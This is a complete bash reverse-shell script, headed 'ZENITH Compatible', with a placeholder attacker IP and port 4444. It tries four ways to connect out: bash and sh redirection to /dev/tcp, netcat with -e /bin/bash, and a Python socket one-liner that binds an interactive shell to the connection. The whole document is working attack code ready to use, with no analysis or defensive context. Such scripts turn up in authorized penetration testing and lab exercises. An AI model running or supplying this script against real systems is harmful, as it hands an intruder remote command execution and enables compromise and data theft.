#!/bin/bash
# Bash Reverse Shell - ZENITH Compatible

IP="YOUR_IP_HERE"
PORT="4444"

# Try multiple methods
if command -v bash &> /dev/null; then
    bash -c "bash -i >& /dev/tcp/$IP/$PORT 0>&1"
elif command -v sh &> /dev/null; then
    sh -c "sh -i >& /dev/tcp/$IP/$PORT 0>&1"
elif command -v nc &> /dev/null; then
    nc $IP $PORT -e /bin/bash
elif command -v python &> /dev/null; then
    python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('$IP',$PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(['/bin/bash','-i'])"
fi